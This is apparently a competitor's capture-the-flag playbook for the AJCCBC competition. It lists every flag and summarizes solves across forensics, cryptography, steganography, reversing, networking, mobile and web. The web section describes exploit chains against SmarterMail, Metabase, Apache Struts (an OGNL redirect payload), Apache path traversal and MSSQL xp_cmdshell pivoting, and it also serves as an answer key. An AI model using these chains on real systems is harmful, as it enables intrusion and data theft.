| 2 | The_Key_is_in_the_Air | Digital Forensics | `flag{SSL_Traf1c_D3crypt3d_Succ3ss}` |
| 3 | Russian Doll | Digital Forensics | `flag{You_Cracked_The_Pin_Armstrong}` |
| 4 | Green vs Red | Digital Forensics | `flag{RGB_1s_Not_Enough}` |
| 5 | The_Artifact | Network Forensic | `flag{n3tw0rk_f0r3ns1cs_v3ry_n0isy}` |
| 6 | Strings Attached | Digital Forensics | `flag{Jimmy_Is_Really_Bad_At_OpSec}` |
| 7 | String Theory | Digital Forensics | `flag{strings_l0v3_TGHJHG78}` |
| 8 | Where is Phil | Digital Forensics | `flag{H3ader_1s_D3str0y3d}` |
| 9 | SQLInjection_suggestion | Network Forensic (AJCCBC) | `CSG_FLAG{did_you_use_scapy?}` |
| 10 | N3: Silent signals | Network Forensic (AJCCBC) | `CSG_FLAG{Y0u_N33d_T0_Parse_DNS_TTL}` |
| 11 | Data Breach | Network Forensic (AJCCBC) | `CSG_FLAG{https://youtu.be/wE11GYxsE7M}` |
| 12 | SCADA Pulse (100) | Cryptography | `AJCCBC{lc_prng_st4t3_r3c0v3ry-7d006fe85184fdb00350647e604acd3a}` |
| 13 | Ticket Sentinel (200) | Cryptography | `AJCCBC{gcm_f0rb1dd3n_gh4sh_k3y-c0df528bedafd8af5cb5a6e7cb78231b}` |
| 14 | Echo KEM (300) | Cryptography | `AJCCBC{lll_sh0rt_v3ct0r_lwe_brk-5a5c640312c6ee24db460c9dab89f99a}` |
| 15 | Covert Pixel Dispatcher (200) | Steganography | `AJCCBC{prng_p1x3l_m4tr1x-aa502a8afd103b526bf8d3f8a8a8f663}` |
| 16 | Silent Resonance (300) | Steganography | `AJCCBC{ultr4s0n1c_c0v3rt_str34m-7b946b9a3e02bc26d15e3d8e51b28257}` |
| 17 | Chimera Gate (100) | Steganography | `AJCCBC{p0lygl0t_tr41l3r-331c8cea864a8b3fd46202c4b4137a15}` |
| 18 | Bastion Sentinel (100) | Reverse Engineering | `AJCCBC{b4st10n_st4t3_m4ch1n3-4d0fbd3cb08e31d445f5f3a8fa8ba8fb}` |
| 19 | Spectre Core (200) | Reverse Engineering | `AJCCBC{sp3ctr3_vm_d1s4ss3mbl3r-239e49647dcbff55196a86bd59272d1b}` |
| 20 | Hyperion Aegis (300) | Reverse Engineering | `AJCCBC{hyp3r10n_j1t_c0nstr41nts-cb7ea159e72dfa9a535bd140f02bffe6}` |
| 21 | Beacon in the Dark (100) | Networking | `AJCCBC{un3ncrypt3d_s3ns0r_chunk_str34m-69513bd5ab12f45abee69696c162b6e9}` |
| 22 | Echoes of Exfiltration (200) | Networking | `AJCCBC{dns_subd0m41n_c0v3rt_3xf1l-f346038e59d23622173734bc6312b5f9}` |
| 23 | Silent Wire (300) | Networking | `AJCCBC{grpc_pr0t0buf_http2_d1ss3ct-6d88331d45745e55d439f183cf09bcf7}` |
| 24 | Shadow Courier (100) | Mobile Security | `AJCCBC{d33p_l1nk_dr0pp3r-f7e289bcabf53dbe35d152ada6d386a6}` |
| 25 | Rogue MDM Core (200) | Mobile Security | `AJCCBC{jn1_sbox_ch3ck5um-7e750c1d7798b48ed0d4499c9467acaf}` |
| 26 | Stealth DRM Guard (300) | Mobile Security | `AJCCBC{fr1da_unh00k_gu4rd-dede786c3f19938f9c9454ad1a8dcba8}` |
| 27 | Sticky Fingers | Forensic | `AJCCBC{usb_sn1ff_sh3llb4g-8e74997a1e763169d9d30fdf08f2f778}` |
| 28 | Mail Server | Web Exploitation | `AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}` |
| 29 | Metabase | Web Exploitation | `AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}` |
| 30 | Iron Monolith (200) | Web Exploitation | `AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}` |
| 31 | Naval Struts | Web Exploitation | `AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}` |
| 32 | NovaCorp Linked Pivot | Web Exploitation | `AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}` |

**Total in this playbook: 32 flags** (11 pre-competition + 21 competition-day).

---

# Part A — Dec 13 pre-competition solves

## A1. Bylnk IoT App (Mobile Forensic)

- **Flag:** `flag{drp32k77.todoinfonet.com}`
- **Artifact:** `blynk-2-27-34.apk`
- **Method:** Unzip the APK and scan every file for flag-shaped strings in ASCII, UTF-16LE, and base64. The only hit was UTF-16 text inside `AndroidManifest.xml`. Plain `strings` misses UTF-16, which is the whole trick.
- **Reusable tool:** `~/workspace/ctf/apk-flag-hunt.py` — 1 hit on Blynk, 0 false hits when tested on the Lakad APK.
- **Lesson:** Always scan APKs in UTF-16 as well as ASCII; manifests and resources are often UTF-16.

## A2. The_Key_is_in_the_Air (Digital Forensics)

- **Flag:** `flag{SSL_Traf1c_D3crypt3d_Succ3ss}`
- **Method:** The capture was TLS 1.3, but a `SSLKEYLOGFILE` was provided. Load the keylog into Wireshark/tshark (`tls.keylog_file`), decrypt the session, and read the plaintext stream.
- **Lesson:** If a pcap ships with a keylog, decryption is a settings change, not cryptanalysis. Check the handout file list first.

## A3. Russian Doll (Digital Forensics)

- **Flag:** `flag{You_Cracked_The_Pin_Armstrong}`
- **Method:** The JPEG had a ZIP appended after the JPEG end-of-image marker. The JPEG comment contained the ZIP password: `Armstrong`. Inside were 77,779 decoy files and exactly 1 real file — filter by size/content instead of opening files by hand.
- **Lesson:** Check for appended data after EOI/IEND, read image comments/metadata early, and expect decoy floods.

## A4. Green vs Red (Digital Forensics)

- **Flag:** `flag{RGB_1s_Not_Enough}`
- **Method:** Ishihara-style PNG. Isolate the green-dominant pixels (green channel clearly above red/blue) and render only those — the hidden text appears.
- **Lesson:** For color-blindness-test images, channel arithmetic beats staring. Try R−G, G−R, and per-channel thresholds.

## A5. The_Artifact (Network Forensic)

- **Flag:** `flag{n3tw0rk_f0r3ns1cs_v3ry_n0isy}`
- **Artifact:** `extraction.pcapng`
- **Method:** The capture was full of 404 junk. Filtering to successful HTTP responses left a single hit: `GET /secret_flag.jpg`. Export that object.
- **Lesson:** Filter by status code first (`http.response.code == 200`); noise challenges hide one good response in thousands of failures.

## A6. Strings Attached (Digital Forensics)

- **Flag:** `flag{Jimmy_Is_Really_Bad_At_OpSec}`
- **Artifact:** `chall_1_needle.img`
- **Method:** Carve deleted files from the disk image. A deleted `kernel_dump.bak` contained a base64 `AuthToken`; decoding it gave the flag.
- **Lesson:** Deleted ≠ gone. Carve first, then grep the carved files for tokens and base64 blobs.

## A7. String Theory (Digital Forensics)

- **Flag:** `flag{strings_l0v3_TGHJHG78}`
- **Artifact:** `challenge.jpg` (cat photo)
- **Method:** `strings`, metadata, LSB, and DCT checks found nothing. `steghide extract -sf challenge.jpg -p ""` (empty password) pulled out an embedded `secret_flag.txt` (28 bytes).
- **Reusable tool:** `~/workspace/ctf/forensic-triage.py`
- **Lesson:** Try steghide with an empty password before brute-forcing; payloads in DCT coefficients are invisible to `strings`.

## A8. Where is Phil (Digital Forensics)

- **Flag:** `flag{H3ader_1s_D3str0y3d}`
- **Artifact:** `chall_2.img`
- **Method:** A deleted `secret.zip` was carved from the image, but its PK header had been zeroed. Restore the `PK\x03\x04` signature, then open it with password `password`.
- **Lesson:** A zeroed header is a repair job, not a dead end. Fix the magic bytes and retry.

## A9. SQLInjection_suggestion (Network Forensic, AJCCBC)

- **Flag:** `CSG_FLAG{did_you_use_scapy?}`
- **Artifact:** `SQLInjection.pcap`
- **Method:** The capture recorded someone else's SQL injection: `UNION SELECT substr(flag,...)` requests exfiltrating the flag a few characters at a time. Reassemble the substr pieces in order.
- **Lesson:** In forensic pcaps, you are often reading the attacker's homework. Extract the query strings and stitch the pieces.

## A10. N3: Silent signals (Network Forensic, AJCCBC)

- **Flag:** `CSG_FLAG{Y0u_N33d_T0_Parse_DNS_TTL}`
- **Artifact:** `N3.zip` → `dns.pcap`
- **Method:** 35 DNS answers, each TTL holding one ASCII character. Read TTLs in packet order and convert to characters.
- **Lesson:** DNS covert channels hide in TTLs, transaction IDs, subdomain labels, and query timing — check the numeric fields, not just the names.

## A11. Data Breach (Network Forensic, AJCCBC)

- **Flag:** `CSG_FLAG{https://youtu.be/wE11GYxsE7M}`
- **Artifact:** `network_DataBreach.pcap`
- **Method:** 3,705 time-based blind SQLi POSTs; only 38 responses were delayed. Those delayed responses mark the true conditions — map them back to the tested characters to rebuild the flag.
- **Note:** Submission was not confirmed in the Dec 13 records.
- **Lesson:** For blind/time-based exfil in a capture, sort by response time; the outliers are the signal.

---

# Part B — Dec 19 competition-day solves (here)

## Cryptography — 3/3

### B1. SCADA Pulse (100)

- **Flag:** `AJCCBC{lc_prng_st4t3_r3c0v3ry-7d006fe85184fdb00350647e604acd3a}`
- **Method:** Telemetry packets were XORed with an LCG keystream. XORing 5 known-plaintext packets recovered 5 consecutive LCG states; solving the recurrence gave `a = 0x5851f42d4c957f2d`, `c = 0x14057b7ef767814f`. Continue the keystream to decrypt the emergency packet.
- **Lesson:** An LCG used as a stream cipher falls to known plaintext: states → parameters → full keystream.

### B2. Ticket Sentinel (200)

- **Flag:** `AJCCBC{gcm_f0rb1dd3n_gh4sh_k3y-c0df528bedafd8af5cb5a6e7cb78231b}`
- **Method:** AES-GCM nonce reuse (the "forbidden attack"). Two tickets under the same nonce leak the GHASH key `H = 0x5599a99531b8bc5a00d2fdfe9bdb523c`; with H, forge a valid `vault_export` ticket (tag `ce67d86ae03ccb7e2735d6fecea77a52`) and decrypt the vault.
- **Lesson:** GCM nonce reuse = authentication key recovery. Check for repeated nonces before anything else.

### B3. Echo KEM (300)

- **Flag:** `AJCCBC{lll_sh0rt_v3ct0r_lwe_brk-5a5c640312c6ee24db460c9dab89f99a}`
- **Method:** LWE-style KEM with a biased secret (`s = 40 + t`). Remove the bias, build a lattice embedding, and LLL-reduce to recover the short ternary vector `t`; decapsulate the shared secret and decrypt the flag.
- **Lesson:** When a "hard" lattice problem has a biased/short secret, centering + LLL embedding is the standard break.

## Steganography — 2/3 submitted + Chimera Gate recovered

### B4. Covert Pixel Dispatcher (200)

- **Flag:** `AJCCBC{prng_p1x3l_m4tr1x-aa502a8afd103b526bf8d3f8a8a8f663}`
- **Method:** Solved and submitted from the challenge zip on Dale's Desktop; the flag name records the technique — a PRNG-seeded pixel matrix selecting/ordering the carrier pixels. Detailed intermediate notes were not preserved in chat, so this entry is flag + technique only.
- **Lesson:** If pixels look random but structured, suspect a seeded PRNG walk over the image; recover the seed/order, then read in that order.

### B5. Silent Resonance (300)

- **Flag:** `AJCCBC{ultr4s0n1c_c0v3rt_str34m-7b946b9a3e02bc26d15e3d8e51b28257}`
- **Artifacts:** `auditorium_ambient.wav` (48 kHz mono) + `sensor_telemetry.log`
- **Method:** The log points at a near-ultrasonic band, 18,500–20,500 Hz, with bursts from +2.000 s to +24.080 s switching between two carriers — binary FSK above hearing. Spectral analysis of the 18–21 kHz band, demodulate the two tones into a bit stream, sync on the frame preamble, and decode.
- **Lesson:** "Ambient" audio + a telemetry log = check the spectrogram above 18 kHz before listening to anything.

### B6. Chimera Gate (100)

- **Flag:** `AJCCBC{p0lygl0t_tr41l3r-331c8cea864a8b3fd46202c4b4137a15}`
- **Artifact:** `badge_verification.png`
- **Method:** Trailer polyglot: a full ZIP concatenated after the PNG `IEND` chunk. PNG decoders stop at IEND and ignore the rest; ZIP readers parse backwards from the End of Central Directory and open it fine. The carved archive contained `exfil_report.txt` with the flag, plus a model-weights manifest/slice as flavor.
- **Status:** Flag recovered in the extracted artifact (`workspace/ctf/stegano/chimera-gate/out/exfil_report.txt`); submission not confirmed in the bee-moh chats.
- **Lesson:** Always check file size vs. logical end. `binwalk`, or simply trying to unzip an image, finds trailer polyglots in seconds.

## Reverse Engineering — 3/3

### B7. Bastion Sentinel (100)

- **Flag:** `AJCCBC{b4st10n_st4t3_m4ch1n3-4d0fbd3cb08e31d445f5f3a8fa8ba8fb}`
- **Artifact:** `bastion_agent` ELF; key format `AUTH-####-####-####`
- **Method:** Validation was a DFA (state machine), not a string compare. Extract the transition table from the binary and walk it to the unique accepting key: `AUTH-7731-9842-8819`. Run the binary with that key to get the payload/flag.
- **Lesson:** No strings + a key format = state machine. Extract the table; don't brute-force 10^12 keys.

### B8. Spectre Core (200)

- **Flag:** `AJCCBC{sp3ctr3_vm_d1s4ss3mbl3r-239e49647dcbff55196a86bd59272d1b}`
- **Artifacts:** `spectre_runner` ELF + `firmware.spc` (564 VM instructions)
- **Method:** Custom VM. Map the opcodes from the runner, write a disassembler for `firmware.spc`, read the token checks, and invert them: token `SP3CTR3!`. Running the VM with the token prints the flag.
- **Lesson:** For VM challenges, the disassembler you write in 20 minutes beats guessing inputs for an hour.

### B9. Hyperion Aegis (300)

- **Flag:** `AJCCBC{hyp3r10n_j1t_c0nstr41nts-cb7ea159e72dfa9a535bd140f02bffe6}`
- **Artifact:** `hyperion_sentinel` stripped ELF; 32-char key
- **Method:** JIT/MBA (mixed boolean-arithmetic) validation reduced to 8 linear equations over 32-bit words with odd determinant — solve the system mod 2^32 properly to get the key `HYP3R10N_AEGIS_J1T_MBA_SOLVER_99`, then run it.
- **Lesson:** MBA obfuscation usually simplifies to linear algebra. Simplify first, solve second.

## Networking — 3/3

### B10. Beacon in the Dark (100)

- **Flag:** `AJCCBC{un3ncrypt3d_s3ns0r_chunk_str34m-69513bd5ab12f45abee69696c162b6e9}`
- **Artifact:** `sensor_stream.pcapng`
- **Method:** 186 UDP/9200 beacon packets carrying typed chunks. Filter to type-3 chunks, order them, and concatenate — the sensor stream was unencrypted.
- **Lesson:** Count protocols/ports first; the odd port with many small packets is the channel.

### B11. Echoes of Exfiltration (200)

- **Flag:** `AJCCBC{dns_subd0m41n_c0v3rt_3xf1l-f346038e59d23622173734bc6312b5f9}`
- **Artifact:** `capture.pcap` (1.3 MB)
- **Method:** DNS queries to `telemetry.ns-edge-sync.com` from 192.168.10.45, session `a7f2`, 27 base32 chunks. The SYN label carried the key token `c4f9a12b`. For each chunk: base32-decode, XOR with the first bytes of `sha256("c4f9a12b:<seq>")`. Concatenated plaintext is gzip → tar → `confidential_report.txt` with the flag. Dead ends checked: repeating XOR, decoy-stream keystream, RC4/PRNG and AES/ChaCha keys from session values, TTL/answer channels.
- **Lesson:** In DNS exfil, the handshake label often *is* the key material. Per-chunk `sha256(token:seq)` XOR is a pattern worth trying early.

### B12. Silent Wire (300)

- **Flag:** `AJCCBC{grpc_pr0t0buf_http2_d1ss3ct-6d88331d45745e55d439f183cf09bcf7}`
- **Artifacts:** `traffic.pcapng` + `sslkeys.log`
- **Method:** TLS 1.3 decrypted with the provided keylog. The suspicious flow went to `telemetry.crowdsentinel-cloud.com` speaking HTTP/2 gRPC; protobuf chunks seq 0–3 (CRC32 verified) concatenated and zlib-decompressed to the flag.
- **Lesson:** Keylog + SNI triage + "which flow is not browsing?" gets you to the covert channel fast.

## Mobile Security — 3/3

### B13. Shadow Courier (100)

- **Flag:** `AJCCBC{d33p_l1nk_dr0pp3r-f7e289bcabf53dbe35d152ada6d386a6}`
- **Artifact:** `DeepLinkDropper.apk` with `assets/vault.enc`
- **Method:** Dex contains a hardcoded token `CYBER-MASTER-2026` plus a salt; SHA256(token+salt) is the AES-CBC key for `vault.enc`. Decrypt offline — no need to run the app.
- **Lesson:** Hardcoded token + encrypted asset = extract, derive, decrypt. Check `assets/` first.

### B14. Rogue MDM Core (200)

- **Flag:** `AJCCBC{jn1_sbox_ch3ck5um-7e750c1d7798b48ed0d4499c9467acaf}`
- **Artifact:** `RogueMDM.apk` with native `libmdmcore.so` (arm64 + x86_64)
- **Method:** Reverse the x86_64 native library (easier than arm64) — JNI S-box/checksum validation. Recovered passcode: `MDM-ALPHA-SEC-26`.
- **Lesson:** When an APK ships two ABIs, reverse the x86_64 build.

### B15. Stealth DRM Guard (300)

- **Flag:** `AJCCBC{fr1da_unh00k_gu4rd-dede786c3f19938f9c9454ad1a8dcba8}`
- **Artifact:** `StealthDRM.apk`, `assets/stage2.bin`, `libdrmguard.so`
- **Method:** `stage2.bin` is ChaCha20-encrypted; reversing the key derivation in the native lib decrypts it to a second dex. In that dex, `LicenseManager` token equations solve to the license key; decrypting the license ciphertext gives the flag. (Frida hooking was the intended dynamic route; static reversal got there too.)
- **Lesson:** Encrypted stage-2 payloads mean the real code is one decryption away — find the key derivation, not the UI.

## Forensic — 1/2

### B16. Sticky Fingers

- **Flag:** `AJCCBC{usb_sn1ff_sh3llb4g-8e74997a1e763169d9d30fdf08f2f778}`
- **Artifacts:** Registry hives (`SYSTEM`, `SOFTWARE`, `NTUSER.DAT`, `UsrClass.dat`), `setupapi.dev.log`
- **Method:** USB/forensic package. A reference to `Q3_Executive_Compensation_Plan.docx` led into the registry; the flag token was hidden in a ShellBag path. Parse hives with a registry parser and grep ShellBag entries.
- **Lesson:** ShellBags remember folders that no longer exist — and challenge authors hide tokens in those paths.

---

# Part C — Dec 19 Web Exploitation solves (Devin/OpenCode, Dale's terminal)

Full originals are on Dale's Desktop as the `*-writeup.md` files; these are faithful summaries.

## C1. Mail Server (SmarterMail)

- **Flag:** `AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}`
- **Recon:** SmarterMail build 9504 leaked in page source — two releases below the fix, vulnerable to two unauthenticated CVEs.
- **Chain:** CVE-2026-23760 unauthenticated admin password reset (`force-reset-password` with `IsSysAdmin`) for takeover; CVE-2026-24423 ConnectToHub RCE — the server fetches a "hub" setup response and runs its `SystemMount.CommandMount` in bash, so a fake hub (exposed via tunnel) gives command execution. Gotcha: `ClusterID` must be a valid GUID or it throws before mounting.
- **Flag split:** Part 1 in admin system messages (`settings.json`), Part 2 in `/app/flag.txt` via the RCE.
- **Lesson:** Version in page source → CVE lookup → chain. Split flags force you to use both bugs.

## C2. Metabase

- **Flag:** `AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}`
- **Recon:** Login page leaks Metabase v0.58.12.
- **Chain:** CVE-2026-72898 unauthenticated SQLi in `POST /api/session/reset_password` (open-map schema lets a `{"raw": "..."}` user-id reach HoneySQL). Instead of resetting a password, plant a `core_session` row with a chosen key (`key_hashed = sha512(key)`) and log in as admin. Rate limit is keyed on the `password` field — unique password per request bypasses it. Then CVE-2026-59827: H2 `CAST(... AS OTHER)` deserialization gadget → RCE; exfiltrate by writing output into a collection description via the internal API.
- **Flag split:** Part 1 in `CLASSIFIED_VAULT` table in the app DB (admin session), Part 2 in `/app/flag.txt` (RCE). Beware decoy cards/fake flags left by other players — verify against seeded data.
- **Lesson:** Session planting beats password resetting; blind RCE still works if the app itself can store your output.

## C3. Iron Monolith (200)

- **Flag:** `AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}`
- **Recon:** Monsta FTP 1.8.8 web client; anonymous login works and exposes `backup_passwords.txt` (~49 staff passwords).
- **Chain:** Credential-stuff the leaked passwords against known usernames — `elena_vance` worked, opening the "Studio Master Archive" with liner-notes PDF + security debrief. The PDF has 107 stems each prefixed with a hex code; hex→ASCII gives a flag-shaped decoy string. The real selector is index parity: characters at stem indices whose binary form has an even number of 1-bits ("evil numbers") spell the flag.
- **Lesson:** The obvious decode was the decoy; the *index* carried the message. Read the debrief hint literally.

## C4. Naval Struts

- **Flag:** `AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}`
- **Recon:** `.action` URLs + `JSESSIONID` = Apache Struts 2; a JSON status endpoint leaks a version. Leaked interim creds and a sealed-records API were decoys.
- **Chain:** S2-016 / CVE-2013-2251 — `redirect:` parameters are evaluated as OGNL (`?redirect:${3*7}` → `Location: /21`). Reset member access, then use the redirect `Location` header itself as the exfil channel: OGNL reads `/app/flag.txt` (FileReader + Scanner) or runs commands (`Runtime.exec`, whitespace-tokenized) and returns output as the redirect target.
- **Lesson:** When the injection result lands in a header, the header is your shell output.

## C5. NovaCorp Linked Pivot

- **Flag:** `AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}`
- **Recon:** Static Apache page hinting at `/opt/webapp/app.conf` and a "Sync Agent Listener" on tcp/10101 — which speaks TDS (MSSQL).
- **Chain:** CVE-2021-41773 Apache path traversal (`/icons/.%2e/...`) reads `/opt/webapp/.env` → live MSSQL creds (failover/legacy creds and the SSH key were decoys). MSSQL linked server `INTERNAL_DB` pivots to the internal host as a read-only sync user. That user holds `IMPERSONATE` on `sql_maint_agent`; `EXECUTE AS LOGIN` + a database-scoped `xp_cmdshell` grant bypasses the disabled server-level setting → `cat /app/flag.txt`.
- **Lesson:** Linked servers + IMPERSONATE grants are the MSSQL pivot pattern. Check `sys.server_permissions` before giving up on read-only.

---

# Part D — Attempted / unsolved (as of ~1:00 PM, Dec 19)

- **Broken_Header** (Dec 13, Digital Forensics) — 0 solves platform-wide; the attached meme-cat JPEG was exhaustively checked (segments/EXIF/ICC slack, embedded signatures, XOR/base64, bit planes, channel differences, SOF dimension patching, LSB variants, JSteg/F5, steghide with 7,860 passwords, outguess) with no flag. Assessed as a likely organizer upload error; a report draft was prepared.
- **Chronos Anomaly** (Forensic) — MFT/$LogFile/EVTX package; encoded PowerShell found in event logs. Extraction was blocked system-side here; flag not recovered in these records. A `chronos_anomaly_extracted` folder exists on Dale's Desktop from terminal work.
- **FindMeMore (100)** (Web) — LFI/path-traversal probing against `download.php` hit a traversal filter (403s); not solved in these records.
- **Danny's Secret** (Web) — SSTI confirmed in template preview (`{{7*7}}` → 49); extraction blocked system-side here; not solved in these records.
- **None Shall Pass (200)** (Web) — gateway challenge; not solved in these records.
- **Heap Express** (Web) — appeared later in the day as the Web total grew; not attempted in these records.
- **Non-map object Programming** (Dec 13 set) — the 100-point solve Dale had not done in the Dec 13 tally.

---

# Part E — The reusable playbook

## First 10 minutes on any challenge

1. Read the brief and file list literally — hints like "evil numbers", "the public API tells a different story", and config paths were all load-bearing.
2. Fingerprint the stack/version from whatever leaks cheapest: page source, JSON endpoints, URL patterns, `Server:` headers, APK/native lib names.
3. Check for appended/trailer data, comments, and metadata before deep analysis (Russian Doll, Chimera Gate, String Theory).
4. Expect decoys: stale creds, fake flags, redacted endpoints, decoy files by the thousand. Corroborate loot with a second source (seeded DB row + image-build file, debrief + flag file).
5. No hints; solve straight through, but park a blocked challenge and take the next category — the score came from breadth.

## Per-category quick checks

- **Crypto:** repeated GCM nonces; LCG/PRNG keystreams with known plaintext; biased/short lattice secrets → center + LLL.
- **Stegano:** trailer polyglots (`binwalk`/unzip the image); steghide empty password; spectrogram above 18 kHz; channel arithmetic on color images; PRNG pixel walks.
- **Reverse:** DFA transition tables instead of brute force; write the VM disassembler; MBA → linear equations mod 2^32.
- **Networking:** keylogs first; odd ports and typed chunks; DNS labels/TTLs as channels; SYN/handshake tokens as key material; SNI triage for the covert flow.
- **Mobile:** `assets/` for encrypted blobs; hardcoded tokens in dex; reverse the x86_64 `.so`; stage-2 payloads are one key-derivation away.
- **Forensic:** carve deleted files; repair zeroed headers; registry ShellBags; filter pcaps to the one successful response; delayed responses = blind exfil signal.
- **Web:** version → CVE chain; plant sessions instead of resetting passwords; exfil through the app itself (card descriptions, `Location` headers, `EXEC AT` tunnels); anonymous/default access and leaked password lists first; MSSQL linked servers + `IMPERSONATE`.

## Tools and scripts kept from this event

- `~/workspace/ctf/apk-flag-hunt.py` — APK flag scanner (ASCII/UTF-16/base64).
- `~/workspace/ctf/forensic-triage.py` — forensic image triage.
- Challenge artifacts under `~/workspace/ctf/` (rev, net, mobile, stegano, forensic) and `~/Desktop/CTF Challenges/` on the Mac.
- Original Web writeups on the Mac Desktop: `mail-server-writeup.md`, `metabase-writeup.md`, `iron-monolith-writeup.md`, `naval-struts-writeup.md`, `novacorp-writeup.md`, `ajccbc-session-writeup.md`.

## Patterns that kept working

- **Version/fingerprint first** — every Web challenge leaked its stack somewhere cheap.
- **Decoys are everywhere** — the real loot was always one layer deeper and corroborated twice.
- **Exfil via side channels** — none of the Web exploits needed a clean shell.
- **Split flags** — half in the app/DB, half on the filesystem; you need both bugs in the chain.
- **The hint is literal** — "evil numbers", "parse DNS TTL", "header is destroyed" all described the exact mechanism.


---

## Source: StarQuest_AJCCBC_Tutorial_Playbook.md

# ASEAN StarQuest (AJCCBC) — Tutorial Playbook

[[IMG:cover.png|ASEAN StarQuest AJCCBC — Tutorial Playbook]]

**By Dale (raphaeldale.o) · 19 December 2026 · No hints used**

Yo. This is the casual, no-BS walkthrough of every AJCCBC challenge we solved on competition day — what the challenge gave us, how we thought about it, the actual process to get the flag, and why it worked. Think of it as a tutorial you can re-run in your head next CTF.

21 flags total: Cryptography 3, Steganography 3, Reverse Engineering 3, Networking 3, Mobile Security 3, Forensic 1, Web Exploitation 5. The Web five were solved with Devin/OpenCode in my terminal; the rest here with bee-moh.

> One honest note: Chimera Gate's flag was recovered from the extracted artifact; submission wasn't confirmed in our chats. Everything else below was submitted.

[[IMG:categories.png|Flags by category]]

[[IMG:timeline.png|Solve timeline]]

## Flag index

| # | Challenge | Category | Flag |
|---|---|---|---|
| 1 | SCADA Pulse (100) | Cryptography | `AJCCBC{lc_prng_st4t3_r3c0v3ry-7d006fe85184fdb00350647e604acd3a}` |
| 2 | Ticket Sentinel (200) | Cryptography | `AJCCBC{gcm_f0rb1dd3n_gh4sh_k3y-c0df528bedafd8af5cb5a6e7cb78231b}` |
| 3 | Echo KEM (300) | Cryptography | `AJCCBC{lll_sh0rt_v3ct0r_lwe_brk-5a5c640312c6ee24db460c9dab89f99a}` |
| 4 | Covert Pixel Dispatcher (200) | Steganography | `AJCCBC{prng_p1x3l_m4tr1x-aa502a8afd103b526bf8d3f8a8a8f663}` |
| 5 | Silent Resonance (300) | Steganography | `AJCCBC{ultr4s0n1c_c0v3rt_str34m-7b946b9a3e02bc26d15e3d8e51b28257}` |
| 6 | Chimera Gate (100) | Steganography | `AJCCBC{p0lygl0t_tr41l3r-331c8cea864a8b3fd46202c4b4137a15}` |
| 7 | Bastion Sentinel (100) | Reverse Engineering | `AJCCBC{b4st10n_st4t3_m4ch1n3-4d0fbd3cb08e31d445f5f3a8fa8ba8fb}` |
| 8 | Spectre Core (200) | Reverse Engineering | `AJCCBC{sp3ctr3_vm_d1s4ss3mbl3r-239e49647dcbff55196a86bd59272d1b}` |
| 9 | Hyperion Aegis (300) | Reverse Engineering | `AJCCBC{hyp3r10n_j1t_c0nstr41nts-cb7ea159e72dfa9a535bd140f02bffe6}` |
| 10 | Beacon in the Dark (100) | Networking | `AJCCBC{un3ncrypt3d_s3ns0r_chunk_str34m-69513bd5ab12f45abee69696c162b6e9}` |
| 11 | Echoes of Exfiltration (200) | Networking | `AJCCBC{dns_subd0m41n_c0v3rt_3xf1l-f346038e59d23622173734bc6312b5f9}` |
| 12 | Silent Wire (300) | Networking | `AJCCBC{grpc_pr0t0buf_http2_d1ss3ct-6d88331d45745e55d439f183cf09bcf7}` |
| 13 | Shadow Courier (100) | Mobile Security | `AJCCBC{d33p_l1nk_dr0pp3r-f7e289bcabf53dbe35d152ada6d386a6}` |
| 14 | Rogue MDM Core (200) | Mobile Security | `AJCCBC{jn1_sbox_ch3ck5um-7e750c1d7798b48ed0d4499c9467acaf}` |
| 15 | Stealth DRM Guard (300) | Mobile Security | `AJCCBC{fr1da_unh00k_gu4rd-dede786c3f19938f9c9454ad1a8dcba8}` |
| 16 | Sticky Fingers | Forensic | `AJCCBC{usb_sn1ff_sh3llb4g-8e74997a1e763169d9d30fdf08f2f778}` |
| 17 | Mail Server | Web Exploitation | `AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}` |
| 18 | Metabase | Web Exploitation | `AJCCBC{m3t4b4s3_cve_2026_72898_sqli_cve_2026_59827_h2_rce_4tIq6vZKw99rTm6n}` |
| 19 | Iron Monolith (200) | Web Exploitation | `AJCCBC{d3stroy_3v1l_c0rp_w1th_p4r1ty_zjG0LrJS5Pd32jI8}` |
| 20 | Naval Struts | Web Exploitation | `AJCCBC{struts2_s2_016_d3cl4ss1f13d_0gnl_rce_v4ult_X6zk4CUjS9c2kt2q}` |
| 21 | NovaCorp Linked Pivot | Web Exploitation | `AJCCBC{n0v4c0rp_p4th_tr4v3rs4l_l1nk3d_mssql_xp_cmdsh3ll_tCGmaZ7LFEezJxsQ}` |

---

# Cryptography

[[IMG:crypto_flow.png|The crypto trio at a glance]]

## 1. SCADA Pulse (100) — breaking an LCG stream cipher

**What you're given:** SCADA telemetry packets, XOR-encrypted, plus enough known plaintext to recognize the structure. One special "emergency" packet you actually need to read.

**The idea:** The keystream comes from an LCG — a linear congruential generator, the classic `state = state * a + c (mod 2^64)` PRNG. LCGs are fast and totally predictable. If you can see a few consecutive states, you can solve for `a` and `c`, then generate the whole keystream yourself forever.

**The process:**
1. XOR each known-plaintext packet with its ciphertext. That cancels the plaintext and leaves the raw keystream — which here *is* the LCG state output. Now you have 5 consecutive states.
2. Set up the recurrence between consecutive states and solve. Differences between states eliminate `c`; ratios of differences give you `a`. We got `a = 0x5851f42d4c957f2d`, `c = 0x14057b7ef767814f`.
3. Roll the LCG forward to the emergency packet's position, XOR, read the flag.

